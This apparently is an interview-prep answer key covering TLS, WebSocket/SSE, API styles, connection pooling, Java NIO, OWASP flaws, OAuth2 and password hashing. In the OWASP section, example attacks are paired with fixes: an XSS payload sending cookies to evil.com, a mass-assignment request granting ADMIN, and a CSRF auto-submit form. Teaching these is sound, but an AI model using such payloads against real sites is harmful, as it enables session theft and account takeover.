  |    {Certificate}                      |  is already encrypted
  |    {CertificateVerify}                |
  |    {Finished}                         |  RTT 1
  |                                       |
  |--- {Finished} ---------------------->|
  |                                       |
  |=== Application Data (encrypted) =====|
```

**Key differences between TLS 1.2 and 1.3:**

| Aspect | TLS 1.2 | TLS 1.3 |
|---|---|---|
| Handshake RTTs | 2 | 1 (0-RTT on resumption) |
| Key exchange | RSA or DHE/ECDHE | ECDHE only (forward secrecy mandatory) |
| Cipher suites | Many (including weak ones) | Only 5 strong AEAD ciphers |
| Handshake encryption | Only after Finished | After ServerHello (most of handshake encrypted) |
| Removed features | -- | RSA key exchange, CBC ciphers, RC4, SHA-1, compression |

**0-RTT resumption (TLS 1.3):**

A returning client can send application data with the very first message
using a pre-shared key from a previous session. The trade-off: 0-RTT data
is **replayable** -- an attacker can capture and resend it. Only safe for
idempotent requests (GET). Spring Boot/Tomcat do not enable 0-RTT by default.

**Certificate chain verification:**

```
Browser trusts:    Root CA (pre-installed in OS/browser trust store)
                      |
                      v
                   Intermediate CA (in server's certificate chain)
                      |
                      v
                   Leaf certificate (server's cert, matches SNI hostname)
```

The server sends the leaf + intermediates. The client validates the chain up
to a trusted root. If any certificate is expired, revoked (CRL/OCSP), or
the hostname does not match, the handshake fails.

**SNI (Server Name Indication):**

The ClientHello includes the hostname (`server_name` extension) so the server
knows which certificate to present when multiple domains share one IP.
Without SNI, virtual hosting over HTTPS would not work.

**Java backend configuration:**

```java
// application.yml -- Spring Boot TLS configuration
server:
  ssl:
    key-store: classpath:keystore.p12      # server's private key + cert
    key-store-password: ${KEY_STORE_PASS}
    key-store-type: PKCS12
    trust-store: classpath:truststore.jks   # trusted CA certs (for mTLS)
    trust-store-password: ${TRUST_STORE_PASS}
    protocol: TLS
    enabled-protocols: TLSv1.3,TLSv1.2     # disable older versions
    ciphers: TLS_AES_256_GCM_SHA384,TLS_AES_128_GCM_SHA256
```

```bash
# Generate a self-signed cert for development
keytool -genkeypair -alias myapp -keyalg RSA -keysize 2048 \
  -storetype PKCS12 -keystore keystore.p12 -validity 365
```

---

<!-- id: networking-os-web/websocket-vs-sse-vs-long-polling -->
### A17. WebSocket vs SSE vs long polling ★★★

**Direct answer:**

**The WebSocket upgrade handshake:**

WebSocket starts as an HTTP/1.1 request with an `Upgrade` header. If the
server agrees, it responds with `101 Switching Protocols` and the connection
switches from HTTP to the WebSocket wire protocol.

```
Client --> Server (HTTP request):
GET /chat HTTP/1.1
Host: example.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13

Server --> Client (HTTP response):
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=

=== From here on, both sides send WebSocket frames (binary protocol) ===
```

After the upgrade, the TCP connection stays open. Both sides can send
messages at any time (full-duplex). No HTTP overhead per message -- just
lightweight WebSocket frames (2-14 bytes of framing per message).

**Comparison of real-time approaches:**

| Aspect | Long Polling | Server-Sent Events (SSE) | WebSocket |
|---|---|---|---|
| Direction | Server -> Client (simulated) | Server -> Client only | **Full-duplex** (both directions) |
| Protocol | HTTP (repeated requests) | HTTP (single long-lived GET) | WebSocket (after HTTP upgrade) |
| Connection | New request per update cycle | Single persistent connection | Single persistent connection |
| Data format | Any (JSON, XML, etc.) | Text only (UTF-8 event stream) | Text or binary frames |
| Browser support | Universal | All modern browsers | All modern browsers |
| Auto-reconnect | Must implement manually | Built-in (`EventSource` API) | Must implement manually |
| HTTP/2 compatible | Yes | Yes (multiplexed) | Yes (RFC 8441 for HTTP/2, RFC 9220 for HTTP/3) |
| Proxy/firewall friendly | Yes (standard HTTP) | Yes (standard HTTP) | Sometimes blocked by proxies |
| Overhead | High (HTTP headers each cycle) | Low (one connection, tiny frames) | Lowest (binary frames) |

**When to choose each:**

- **Long polling**: Legacy browser support needed, or when updates are
  infrequent (every 30+ seconds). Simple to implement but wastes resources.

- **SSE**: Server-to-client push only (notifications, live feeds, stock
  tickers, log streaming). Simpler than WebSocket, automatic reconnection,
  works through HTTP/2 without issues.

- **WebSocket**: Bidirectional real-time communication (chat, collaborative
  editing, gaming, real-time dashboards with client commands). Use when the
  client needs to send frequent messages back to the server.

**Spring Boot implementations:**

```java
// --- WebSocket with STOMP (Spring Boot) ---
@Configuration
@EnableWebSocketMessageBroker
public class WebSocketConfig implements WebSocketMessageBrokerConfigurer {
    @Override
    public void registerStompEndpoints(StompEndpointRegistry registry) {
        registry.addEndpoint("/ws").setAllowedOrigins("*").withSockJS();
    }
    @Override
    public void configureMessageBroker(MessageBrokerRegistry registry) {
        registry.enableSimpleBroker("/topic");
        registry.setApplicationDestinationPrefixes("/app");
    }
}

@Controller
public class ChatController {
    @MessageMapping("/chat")
    @SendTo("/topic/messages")
    public ChatMessage send(ChatMessage message) {
        return message;  // broadcast to all subscribers
    }
}
```

```java
// --- SSE with Spring WebFlux ---
@RestController
public class EventController {
    @GetMapping(value = "/events", produces = MediaType.TEXT_EVENT_STREAM_VALUE)
    public Flux<ServerSentEvent<String>> streamEvents() {
        return Flux.interval(Duration.ofSeconds(1))
            .map(seq -> ServerSentEvent.<String>builder()
                .id(String.valueOf(seq))
                .event("heartbeat")
                .data("tick " + seq)
                .build());
    }
}
```

---

<!-- id: networking-os-web/rest-vs-grpc-vs-graphql-trade-offs -->
### A18. REST vs gRPC vs GraphQL -- trade-offs ★★★

**Direct answer:**

| Aspect | REST | gRPC | GraphQL |
|---|---|---|---|
| Wire format | Text (JSON, rarely XML) | Binary (Protocol Buffers) | Text (JSON) |
| Contract | OpenAPI/Swagger (optional) | `.proto` files (required, strict) | Schema (SDL, required, strict) |
| Transport | HTTP/1.1 or HTTP/2 | HTTP/2 (required) | HTTP (any version) |
| Streaming | No native support (use SSE/WS) | Bidirectional streaming built-in | Subscriptions (over WebSocket) |
| Code generation | Optional (OpenAPI codegen) | First-class (protoc generates client+server stubs) | First-class (schema generates types) |
| Browser support | Native | Needs gRPC-Web proxy (Envoy) | Native |
| Payload size | Larger (JSON + verbose keys) | Smallest (binary, field numbers) | Medium (JSON, but client picks fields) |
| Caching | HTTP caching (GET is cacheable) | No HTTP caching (all POST) | Difficult (all POST to one endpoint) |
| Learning curve | Low | Medium | Medium-High |

**When to use each:**

**REST** -- the default choice:
- Public APIs consumed by third parties
- Simple CRUD operations
- When HTTP caching matters (CDN-friendly)
- Broad client support needed (browsers, mobile, CLI)
- Already well-understood by the team

**gRPC** -- internal services, performance-critical:
- Microservice-to-microservice communication (low-latency, high-throughput)
- Polyglot environments (protoc generates code for 10+ languages)
- Streaming needed (real-time data pipelines, bidirectional communication)
- Strict contract enforcement is valuable (breaking changes detected at
  compile time)
- Not great for browser clients without a proxy layer

**GraphQL** -- flexible client-driven queries:
- Mobile clients that need to minimize data transfer (fetch exactly the
  fields needed, no over/under-fetching)
- Multiple frontend teams with different data needs from the same backend
- Aggregating data from multiple backend services into one API
- Rapid frontend iteration without backend changes
- Beware: N+1 query problems, complexity in authorization per field,
  difficult to rate-limit

**Versioning:**

| Approach | REST | gRPC | GraphQL |
|---|---|---|---|
| Strategy | URL versioning (`/v1/users`), header versioning, or media type | Proto field numbers: add new fields (backward-compatible), never reuse field numbers | Schema evolution: add fields (backward-compatible), deprecate with `@deprecated` |
| Breaking changes | New version (`/v2/`) | New service version in `.proto` package | Rare -- additive changes are non-breaking |

**Error handling:**

```
REST:     HTTP status codes (400, 404, 500) + JSON error body
gRPC:     Status codes (OK, NOT_FOUND, INTERNAL, etc.) + Status details
GraphQL:  Always HTTP 200, errors in { "errors": [...] } array
          (makes monitoring harder -- 200 does not mean success)
```

**Java examples:**

```java
// REST (Spring Boot)
@RestController
@RequestMapping("/api/v1/users")
public class UserController {
    @GetMapping("/{id}")
    public ResponseEntity<User> getUser(@PathVariable Long id) { ... }
}

// gRPC (grpc-java)
public class UserService extends UserServiceGrpc.UserServiceImplBase {
    @Override
    public void getUser(GetUserRequest req,
                        StreamObserver<UserResponse> observer) {
        observer.onNext(UserResponse.newBuilder()
            .setId(req.getId()).setName("Alice").build());
        observer.onCompleted();
    }
}

// GraphQL (Spring for GraphQL)
@Controller
public class UserGraphQLController {
    @QueryMapping
    public User userById(@Argument Long id) { ... }
}
```

---

<!-- id: networking-os-web/connection-pooling-http-and-database-why -->
### A19. Connection pooling (HTTP and database) -- why it matters ★★

**Direct answer:**

**The cost of a new connection:**

| Connection type | Setup cost | Why it is expensive |
|---|---|---|
| TCP | 1.5 RTT (SYN, SYN-ACK, ACK) | Network round-trips, OS socket allocation, buffer allocation |
| TCP + TLS | 2-3 RTT (TCP + TLS handshake) | Cryptographic operations (key exchange, certificate validation) |
| Database (e.g., PostgreSQL) | TCP + TLS + auth + process fork | DB creates a backend process/thread, allocates memory, authenticates |

For a database connection, setup can take 50-200ms. If you create one per
request at 1000 req/s, you spend 50-200 seconds of aggregate connection
setup time per second -- clearly unsustainable.

**HTTP connection reuse (keep-alive):**

```
HTTP/1.0:  One request per TCP connection (default).
           Connection: keep-alive was a non-standard extension.

HTTP/1.1:  Keep-alive is the DEFAULT. Connection persists for multiple
           requests (but still one-at-a-time per connection).
           Connection: close explicitly ends it.

HTTP/2:    Single connection carries all streams (multiplexed).
           Keep-alive is implicit and mandatory.
```

**Database connection pooling (HikariCP):**

A connection pool maintains a set of pre-established database connections
that application threads borrow and return.

```
Application Thread 1 --\
Application Thread 2 ---+--> Pool [conn1, conn2, ..., connN] --> Database
Application Thread 3 --/        borrow()     return()
...
Application Thread M --/

M threads, N connections (N << M typically)
```

**HikariCP configuration (the most common Java pool):**

```yaml
spring:
  datasource:
    hikari:
      maximum-pool-size: 10       # max connections in the pool
      minimum-idle: 5             # min idle connections maintained
      idle-timeout: 600000        # 10 min -- close idle connections after this
      max-lifetime: 1800000       # 30 min -- retire connections before DB timeout
      connection-timeout: 30000   # 30 sec -- max wait for a connection from pool
      validation-timeout: 5000    # 5 sec -- max time to validate a connection
      leak-detection-threshold: 60000  # warn if connection not returned in 60 sec
```

**Pool sizing -- the formula that surprises people:**

HikariCP's wiki recommends: `pool size = (core_count * 2) + disk_spindles`

For most cloud deployments with SSDs: **10-20 connections** is optimal for
a single application instance. More connections means more contention on the
database side (lock contention, context switches, cache thrashing).

**What goes wrong:**

| Problem | Symptom | Cause |
|---|---|---|
| Pool too small | `ConnectionTimeoutException`, high p99 latency | Threads wait for connections; throughput bottleneck |
| Pool too large | Database CPU spikes, increased query latency | Too many concurrent queries cause lock contention, context switches |
| Connection leak | Pool exhaustion over time | Code borrows a connection but never returns it (missing `close()` / try-with-resources) |
| Stale connections | Random `SQLExceptions` on first query | Database closed the connection (firewall timeout, DB restart) but pool did not detect it |

**Connection validation strategies:**

```java
// HikariCP validates connections before handing them to your code
// Option 1: lightweight query (traditional)
spring.datasource.hikari.connection-test-query=SELECT 1

// Option 2: JDBC4 isValid() -- preferred, no query overhead
// HikariCP uses this by default if the driver supports JDBC4
```

**HTTP client connection pooling (e.g., Apache HttpClient, OkHttp):**

```java
// Apache HttpClient 5 -- connection pool configuration
PoolingHttpClientConnectionManager connManager =
    PoolingHttpClientConnectionManagerBuilder.create()
        .setMaxConnTotal(200)         // total connections across all routes
        .setMaxConnPerRoute(50)       // max connections per host:port
        .build();

CloseableHttpClient client = HttpClients.custom()
    .setConnectionManager(connManager)
    .evictIdleConnections(TimeValue.ofMinutes(5))
    .build();
// Reuse this client instance across your application (it is thread-safe)
```

---

<!-- id: networking-os-web/non-blocking-i-o-epoll-kqueue-and-java -->
### A20. Non-blocking I/O -- epoll, kqueue, and Java NIO ★★★

**Direct answer:**

**The problem with blocking I/O:**

In the classic thread-per-connection model, each connection gets its own
thread. When a thread calls `read()` on a socket with no data available,
it blocks -- the OS suspends it until data arrives. With 10,000 concurrent
connections you need 10,000 threads, each consuming ~1 MB of stack memory
(10 GB) and generating heavy context-switch overhead.

```
Thread-per-connection (blocking):

Thread 1 --> read(socket1)  [blocked, waiting for data...]
Thread 2 --> read(socket2)  [blocked, waiting for data...]
Thread 3 --> read(socket3)  [blocked, waiting for data...]
...
Thread N --> read(socketN)  [blocked, waiting for data...]

10,000 connections = 10,000 threads = ~10 GB stack memory + massive context switching
```

**I/O multiplexing -- one thread, many connections:**

Instead of blocking on one socket, a thread registers interest in many
sockets and asks the OS: "which of these have data ready?" Only then does
it read from the ready ones.

| Mechanism | OS | Scalability | How it works |
|---|---|---|---|
| `select` | All POSIX | O(n) per call, max 1024 FDs | Copies FD set to kernel each call, kernel scans all |
| `poll` | All POSIX | O(n) per call, no FD limit | Like select but uses a list (no FD_SETSIZE limit) |
| `epoll` | Linux | **O(1)** for ready events | Kernel maintains interest list; returns only ready FDs |
| `kqueue` | macOS/BSD | **O(1)** for ready events | Similar to epoll; event-based, very efficient |
| `IOCP` | Windows | **O(1)**, completion-based | Completion ports -- kernel notifies when I/O is *done* |

**epoll in detail (Linux):**

```c
// 1. Create an epoll instance
int epfd = epoll_create1(0);

// 2. Register sockets you care about
struct epoll_event ev;
ev.events = EPOLLIN;        // interested in "readable" events
ev.data.fd = client_socket;
epoll_ctl(epfd, EPOLL_CTL_ADD, client_socket, &ev);

// 3. Wait for events (blocks until at least one socket is ready)
struct epoll_event events[MAX_EVENTS];
int nready = epoll_wait(epfd, events, MAX_EVENTS, timeout_ms);

// 4. Process only the ready sockets
for (int i = 0; i < nready; i++) {
    read(events[i].data.fd, buffer, sizeof(buffer));
}
```

The key insight: `epoll_wait` returns *only the sockets that are ready*.
With 10,000 connections but only 3 ready, it returns 3 entries -- not 10,000.

**Java NIO -- mapping to OS facilities:**

```
Java NIO concept         OS-level equivalent
--------------------     -------------------
Channel                  File descriptor (socket FD)
Selector                 epoll (Linux) / kqueue (macOS) / IOCP (Windows)
SelectionKey             Registered interest (READ, WRITE, ACCEPT, CONNECT)
ByteBuffer               User-space buffer for zero-copy I/O
```

```java
// Java NIO event loop -- the core pattern
Selector selector = Selector.open();

ServerSocketChannel server = ServerSocketChannel.open();
server.bind(new InetSocketAddress(8080));
server.configureBlocking(false);
server.register(selector, SelectionKey.OP_ACCEPT);

while (true) {
    selector.select();  // blocks until events (calls epoll_wait under the hood)

    Iterator<SelectionKey> keys = selector.selectedKeys().iterator();
    while (keys.hasNext()) {
        SelectionKey key = keys.next();
        keys.remove();

        if (key.isAcceptable()) {
            SocketChannel client = server.accept();
            client.configureBlocking(false);
            client.register(selector, SelectionKey.OP_READ);
        } else if (key.isReadable()) {
            SocketChannel client = (SocketChannel) key.channel();
            ByteBuffer buf = ByteBuffer.allocate(1024);
            int bytesRead = client.read(buf);
            // process data...
        }
    }
}
```

**Netty -- building on Java NIO:**

Netty wraps Java NIO (and uses native epoll/kqueue transports for better
performance) and provides a clean abstraction:

```java
// Netty server bootstrap
EventLoopGroup bossGroup = new NioEventLoopGroup(1);    // accepts connections
EventLoopGroup workerGroup = new NioEventLoopGroup();    // handles I/O (default: 2 * cores)

ServerBootstrap b = new ServerBootstrap();
b.group(bossGroup, workerGroup)
 .channel(NioServerSocketChannel.class)
 .childHandler(new ChannelInitializer<SocketChannel>() {
     @Override
     protected void initChannel(SocketChannel ch) {
         ch.pipeline().addLast(
             new HttpServerCodec(),
             new HttpObjectAggregator(65536),
             new MyBusinessHandler()       // your logic here
         );
     }
 });

b.bind(8080).sync();
```

Netty's threading model: a small number of event loop threads (typically
`2 * CPU cores`), each managing thousands of connections via the Selector.
Never block an event loop thread -- offload blocking work (DB calls, file
I/O) to a separate thread pool.

**Non-blocking I/O vs virtual threads (JDK 21+):**

| Approach | Programming model | Scalability | Complexity |
|---|---|---|---|
| Thread-per-connection (blocking) | Simple, synchronous | Poor (thousands of threads) | Low |
| NIO / Netty (non-blocking) | Callback/event-driven, complex | Excellent (millions of connections) | High (callback hell, state machines) |
| Virtual threads (JDK 21) | Simple, synchronous (looks blocking) | Excellent (millions of virtual threads) | Low |

Virtual threads give you the **simplicity** of thread-per-connection with
the **scalability** of non-blocking I/O. When a virtual thread blocks on
I/O, the JVM unmounts it from its carrier (platform) thread, freeing the
carrier to run other virtual threads. No OS context switch.

```java
// Virtual threads -- simple blocking code that scales
try (var executor = Executors.newVirtualThreadPerTaskExecutor()) {
    for (int i = 0; i < 100_000; i++) {
        executor.submit(() -> {
            // This looks blocking but scales like non-blocking I/O
            String result = httpClient.send(request, BodyHandlers.ofString()).body();
            processResult(result);
        });
    }
}
```

**When to use each:**

- **Netty / non-blocking NIO**: Custom protocols, proxy servers, extremely
  high connection counts (1M+), or when you need raw performance and control.
  Frameworks like Spring WebFlux and Vert.x build on this.
- **Virtual threads**: New Java applications where the team prefers
  synchronous code. Spring Boot 3.2+ supports virtual threads with a
  single config property: `spring.threads.virtual.enabled=true`.
- **Thread-per-connection**: Only for low-concurrency internal tools where
  simplicity trumps scalability.

---

## SECURITY

---

<!-- id: networking-os-web/owasp-top-10-spot-the-vulnerabilities -->
### A21. OWASP Top 10 -- spot the vulnerabilities ★★★

**Direct answer -- four vulnerabilities:**

---

#### Vulnerability 1: Reflected XSS (OWASP A7 -- Cross-Site Scripting)

**The problem:** `query` is added to the model and rendered in the template.
If the template uses unescaped output (e.g., `th:utext="${query}"` in
Thymeleaf or `<%= query %>` in JSP), an attacker can inject JavaScript:

```
GET /search?query=<script>document.location='https://evil.com/steal?c='+document.cookie</script>
```

**The fix:**

1. Always use escaped output: `th:text="${query}"` (not `th:utext`).
2. Set Content Security Policy headers to block inline scripts.
3. Use Spring Security's built-in XSS header:

```java
@Bean
public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http.headers(h -> h
        .contentSecurityPolicy(csp -> csp
            .policyDirectives("default-src 'self'; script-src 'self'"))
        .xssProtection(xss -> xss.headerValue(
            XXssProtectionHeaderWriter.HeaderValue.ENABLED_MODE_BLOCK))
    );
    return http.build();
}
```

---

#### Vulnerability 2: Mass Assignment (OWASP A1 -- Broken Access Control)

**The problem:** `@ModelAttribute User user` binds ALL request parameters to
all fields of the `User` class. An attacker can submit:

```
POST /profile
username=alice&email=alice@evil.com&role=ADMIN&enabled=true
```

The `role` and `enabled` fields get overwritten.

**The fix:** Use a DTO that only exposes safe fields:

```java
public record ProfileUpdateRequest(
    String displayName,
    String email,
    String bio
) {}

@PostMapping("/profile")
public String updateProfile(@ModelAttribute ProfileUpdateRequest request) {
    userService.updateProfile(getCurrentUser(), request);
    return "redirect:/profile";
}
```

Alternatively, use `@InitBinder` to whitelist allowed fields:

```java
@InitBinder
public void initBinder(WebDataBinder binder) {
    binder.setAllowedFields("displayName", "email", "bio");
}
```

---

#### Vulnerability 3: CSRF (OWASP A1 -- Broken Access Control)

**The nuance:** Spring Security enables CSRF protection by default for
state-changing methods (POST, PUT, DELETE). So if Spring Security is on
the classpath and configured, the `/transfer` and `/profile` endpoints
are already CSRF-protected via a synchronizer token.

**Where it goes wrong:**
- If someone disables CSRF (`.csrf(csrf -> csrf.disable())`) for convenience.
- If the form does not include the CSRF token: `<input type="hidden"
  name="_csrf" th:value="${_csrf.token}"/>`.
- If using a SPA with fetch/axios, the CSRF token must be read from a cookie
  (`XSRF-TOKEN`) and sent as a header (`X-XSRF-TOKEN`).

**Attack scenario without CSRF protection:**

```html
<!-- on evil.com -->
<form action="https://bank.com/transfer" method="POST">
  <input type="hidden" name="toAccount" value="666"/>
  <input type="hidden" name="amount" value="10000"/>
</form>
<script>document.forms[0].submit();</script>
```

The victim's browser sends their session cookie automatically.

---

#### Vulnerability 4: Missing Rate Limiting (OWASP A4 -- Insecure Design)

**The problem:** The `/transfer` endpoint has no rate limiting. An attacker
(or compromised account) can send thousands of transfer requests per second.

**The fix -- multiple layers:**

```java
// 1. Using Bucket4j with Spring Boot
@PostMapping("/transfer")
@RateLimiter(name = "transferLimit")  // Resilience4j
public String transfer(@RequestParam Long toAccount,
                       @RequestParam BigDecimal amount) {
    accountService.transfer(getCurrentUser(), toAccount, amount);
    return "redirect:/dashboard";
}

// application.yml
// resilience4j.ratelimiter.instances.transferLimit:
//   limitForPeriod: 5
//   limitRefreshPeriod: 60s
//   timeoutDuration: 0
```

Also consider:
- API gateway rate limiting (e.g., Spring Cloud Gateway, Kong, nginx).
- Per-user, per-IP, and global rate limits.
- CAPTCHA for sensitive operations.

**Common misconception:** Thinking CSRF protection alone prevents abuse.
CSRF stops *cross-site* requests, but rate limiting stops *authenticated
abuse* -- they address different threats.

---

<!-- id: networking-os-web/oauth2-openid-connect-authorization-code -->
### A22. OAuth2 / OpenID Connect -- Authorization Code flow ★★★

**Direct answer -- the flow:**

```mermaid
sequenceDiagram
    participant U as User/Browser
    participant A as App (Client)
    participant AS as Auth Server
    participant RS as Resource Server

    U->>A: Click "Login"
    A->>A: Generate code_verifier + code_challenge (PKCE)
    A->>U: Redirect to Auth Server
    U->>AS: /authorize?response_type=code&code_challenge=...
    AS->>U: Show login page
    U->>AS: Enter credentials
    AS->>U: Redirect to App with authorization code
    U->>A: Callback with ?code=abc123
    A->>AS: POST /token (code + code_verifier)
    AS->>AS: Verify code_verifier matches code_challenge
    AS->>A: access_token + id_token + refresh_token
    A->>RS: API call with Authorization: Bearer {access_token}
    RS->>A: Protected resource
```

```
 Browser              Client App            Auth Server           Resource Server
    |                     |                      |                       |
    |-- (1) Click Login ->|                      |                       |
    |                     |-- (2) Redirect ------>|                       |
    |<--- 302 to auth server ----|                |                       |
    |-- (3) Login + Consent ---->|                |                       |
    |                            |                |                       |
    |<--- (4) Redirect with authorization code ---|                       |
    |-- (4) code to Client App ->|                |                       |
    |                     |-- (5) Exchange code + |                       |
    |                     |      client_secret -->|                       |
    |                     |<-- (6) access_token + |                       |
    |                     |       id_token -------|                       |
    |                     |                       |                       |
    |                     |-- (7) API call + access_token --------------->|
    |                     |<-- (8) Protected resource -------------------|
    |<-- (9) Render ------|                       |                       |
```

---

**1. Access token vs ID token:**

| Property | Access Token | ID Token |
|---|---|---|
| Purpose | Authorization -- access a resource | Authentication -- prove who the user is |
| Audience | Resource server (API) | Client application |
| Standard | OAuth 2.0 | OpenID Connect (layer on top of OAuth 2.0) |
| Format | Opaque string or JWT | Always a JWT |
| Contents | Scopes, expiry, issuer | User claims: sub, name, email, nonce |
| Should API validate? | Yes | No -- the API should only see access tokens |

**2. Why is implicit flow deprecated?**

The implicit flow returned the access token directly in the URL fragment
(`#access_token=...`). Problems:

- Token exposed in browser history, referrer headers, and server logs.
- No way to verify the token was issued for this client (token injection).
- No refresh tokens -- user must re-authenticate when it expires.
- Cannot use PKCE.

The Authorization Code flow with PKCE is now the recommended flow for all
clients, including SPAs.

**3. PKCE (Proof Key for Code Exchange):**

PKCE (pronounced "pixy") prevents authorization code interception attacks.

```
1. Client generates a random code_verifier (43-128 chars)
2. Client computes code_challenge = BASE64URL(SHA256(code_verifier))
3. Authorization request includes code_challenge + method=S256
4. Auth server stores the code_challenge with the authorization code
5. Token exchange request includes the original code_verifier
6. Auth server verifies: SHA256(code_verifier) == stored code_challenge
```

**Why it matters for SPAs:** SPAs cannot securely store a `client_secret`
(it would be visible in JavaScript). PKCE replaces the client secret with
a dynamic, one-time challenge. Even if an attacker intercepts the
authorization code, they cannot exchange it without the `code_verifier`.

**4. The `state` parameter:**

A random, unguessable value tied to the user's session. Prevents CSRF
attacks on the OAuth flow. The client generates it before the redirect,
and verifies it matches when the authorization code comes back.

**5. Token storage in SPAs:**

| Storage | XSS risk | CSRF risk | Recommendation |
|---|---|---|---|
| `localStorage` | High -- JS can read it | None | Avoid for tokens |
| `sessionStorage` | High -- JS can read it | None | Slightly better (tab-scoped) |
| HttpOnly cookie | None -- JS cannot read | Needs CSRF token | Best for access tokens |
| In-memory (closure) | Low -- harder to extract | None | Good for short-lived tokens |

Best practice: Use the Backend-for-Frontend (BFF) pattern. The SPA never
sees tokens -- the BFF handles OAuth and sets an HttpOnly session cookie.

**Common misconception:** Believing OAuth 2.0 handles authentication. OAuth 2.0
is an *authorization* framework. OpenID Connect adds the authentication layer
on top (the ID token). Using OAuth alone for "login" without OIDC is insecure
because an access token does not prove identity.

---

<!-- id: networking-os-web/password-storage-whats-wrong-with-this -->
### A23. Password storage -- what's wrong with this code? ★★

**Direct answer:** Three critical flaws:

1. **No salt:** Identical passwords produce identical hashes, enabling
   rainbow table attacks and revealing which users share the same password.
2. **SHA-256 is too fast:** A modern GPU can compute ~10 billion SHA-256
   hashes per second. An 8-character password can be brute-forced in hours.
3. **No work factor:** SHA-256 has no tunable cost parameter. As hardware
   gets faster, it stays the same speed.

**Definitions:**

- **Salt:** A unique random value generated per user, stored alongside the
  hash. Ensures that the same password produces different hashes for
  different users, defeating rainbow tables and batch cracking.
- **Pepper:** A secret value (not stored in the database) appended to the
  password before hashing. Stored in application config or a secrets
  manager. Even if the database is stolen, the attacker also needs the
  pepper.
- **Work factor:** A parameter that controls how computationally expensive
  the hash function is. For bcrypt, this is the "cost" (log2 of iterations,
  typically 10-12). For argon2, it includes memory, iterations, and
  parallelism. The work factor is increased over time as hardware improves.

**Why bcrypt/argon2 are better:**

| Property | SHA-256 | bcrypt | argon2id |
|---|---|---|---|
| Speed | ~10B hashes/sec (GPU) | ~30K hashes/sec (cost=12) | Tunable |
| Built-in salt | No | Yes (128-bit) | Yes |
| Work factor | None | Cost parameter | Memory + time + parallelism |
| GPU resistance | None | Moderate (Blowfish) | High (memory-hard) |
| Recommendation | Never for passwords | Good | Best (OWASP #1 choice) |

**Corrected code using bcrypt (Spring Security):**

```java
import org.springframework.security.crypto.bcrypt.BCryptPasswordEncoder;

public class AuthService {
    // BCryptPasswordEncoder handles salt generation and embedding
    private final BCryptPasswordEncoder encoder = new BCryptPasswordEncoder(12); // cost = 12

    public void register(String username, String password) {
        // encode() generates a random salt and returns "$2a$12$<salt><hash>"
        String encoded = encoder.encode(password);
        userRepository.save(new User(username, encoded));
    }

    public boolean login(String username, String password) {
        User user = userRepository.findByUsername(username);
        // matches() extracts the salt from the stored hash and re-hashes
        return encoder.matches(password, user.getPasswordHash());
    }
}
```

**Corrected code using argon2 (Spring Security 5.3+):**

```java
import org.springframework.security.crypto.argon2.Argon2PasswordEncoder;

public class AuthService {
    // saltLength, hashLength, parallelism, memory (KB), iterations
    private final Argon2PasswordEncoder encoder =
        new Argon2PasswordEncoder(16, 32, 1, 65536, 3);

    public void register(String username, String password) {
        String encoded = encoder.encode(password);
        userRepository.save(new User(username, encoded));
    }

    public boolean login(String username, String password) {
        User user = userRepository.findByUsername(username);
        return encoder.matches(password, user.getPasswordHash());
    }
}
```

**Important implementation details:**

- Never write your own hashing/salting logic -- use a battle-tested library.
- The salt is embedded in the output string (`$2a$12$...` for bcrypt),
  so you do not need a separate salt column.
- Use constant-time comparison (which `matches()` does internally) to
  prevent timing attacks.
- Tune the work factor so that hashing takes ~250ms on your hardware.
  This is imperceptible for a login but makes brute-forcing infeasible.

**Common misconception:** Thinking that adding a salt to SHA-256 makes it
secure. Salting only prevents rainbow tables. The fundamental problem with
SHA-256 is speed -- even with a unique salt, an attacker can brute-force
individual hashes at billions per second. You need a *slow* hash function.

---

*Answers A1-A23. Questions in [questions.md](questions.md).*
